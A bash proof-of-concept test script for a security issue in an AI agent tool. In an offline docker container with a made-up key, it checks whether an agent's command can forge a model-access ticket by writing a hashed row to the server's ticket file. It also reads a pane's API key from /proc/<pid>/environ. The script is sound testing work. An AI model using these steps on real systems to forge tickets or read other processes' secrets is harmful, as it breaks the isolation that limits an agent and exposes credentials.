#!/bin/bash
# Can a command of an agent forge a pane's ticket, and what can it read of a real one? (issues #81 and #82)
#
#   scripts/proof/pane-ticket.sh <image> [name]      on a computer with docker; no network, no model, a made-up key
#   BIN=<path of a purrclaws binary> puts that one in place of the image's
#
# A row of model-tickets.json is the SHA-256 of a ticket, a herdr session and a pane. With no herdr here, the server answers
# 401 to a ticket it does not know, and something else (it cannot ask herdr about the pane) to one it does.
set -euo pipefail
image=${1:?usage: pane-ticket.sh <image> [name]}; c=${2:-pc-pane-ticket}
tmp=$(mktemp -d); echo made-up-key > "$tmp/glm_key"
gone() { docker rm --force "$c" > /dev/null 2>&1 || true; docker volume rm "$c-home" "$c-data" > /dev/null 2>&1 || true; }
trap gone EXIT; gone
docker run -d --name "$c" --init --network none --memory 900m -v "$tmp/glm_key:/run/secrets/glm_key:ro" \
  -v "$c-home:/home/purr" -v "$c-data:/var/lib/purrclaws" ${BIN:+-v "$BIN:/usr/local/bin/purrclaws:ro"} "$image" > /dev/null

purr() { docker exec -u purr "$c" sh -c "$1"; }
up() { for _ in $(seq 1 120); do docker exec "$c" curl -fsS -m 2 http://127.0.0.1:4747/api/working > /dev/null 2>&1 && return; sleep 0.25; done; docker logs "$c" | tail; exit 1; }
ticket=pbm_forged00000000000000000000000000000000
row="[{\"id\":\"$(printf %s "$ticket" | sha256sum | cut -d' ' -f1)\",\"hsession\":\"team\",\"pane\":\"w1:p1\"}]"
ask() { docker exec "$c" curl -s -o /dev/null -w '%{http_code}' -H "authorization: Bearer $ticket" -d '{}' http://127.0.0.1:4747/api/model/zai/chat/completions; }
data=/var/lib/purrclaws/data
up

echo "a command writes its own row where the server reads it:"
purr "echo '$row' > $data/model-tickets.json" 2>&1 | sed 's/^/  /' || true
echo "and in the home folder, where the data was before the fence:"
purr "mkdir -p ~/.config/purrbot && echo '$row' > ~/.config/purrbot/model-tickets.json && echo '  written'"
docker restart -t 5 "$c" > /dev/null; up
echo "after a restart, its ticket gets: $(ask)"

# the control: the same row, put there by root, is one the server knows
docker exec -u root "$c" sh -c "echo '$row' > $data/model-tickets.json && chown purr:purr $data/model-tickets.json"
docker restart -t 5 "$c" > /dev/null; up
echo "control, the same row written by root: $(ask)"

echo
echo "what stands in a pane's program (omp runs on bun) is read by any other command of the same user:"
docker exec -d -u purr -e ZAI_API_KEY=pbm_made-up-ticket-of-a-pane "$c" bun -e 'await Bun.sleep(60000)'
sleep 1
purr 'for p in $(pgrep -x bun); do cat /proc/$p/environ 2>/dev/null | tr "\0" "\n" | grep "^ZAI_API_KEY="; done' | sed 's/^/  /'
echo "and the pane's shell starts from files that a command writes:"
purr 'ls -ld ~ | awk "{print \"  \" \$1, \$3, \"/home/purr\"}"'
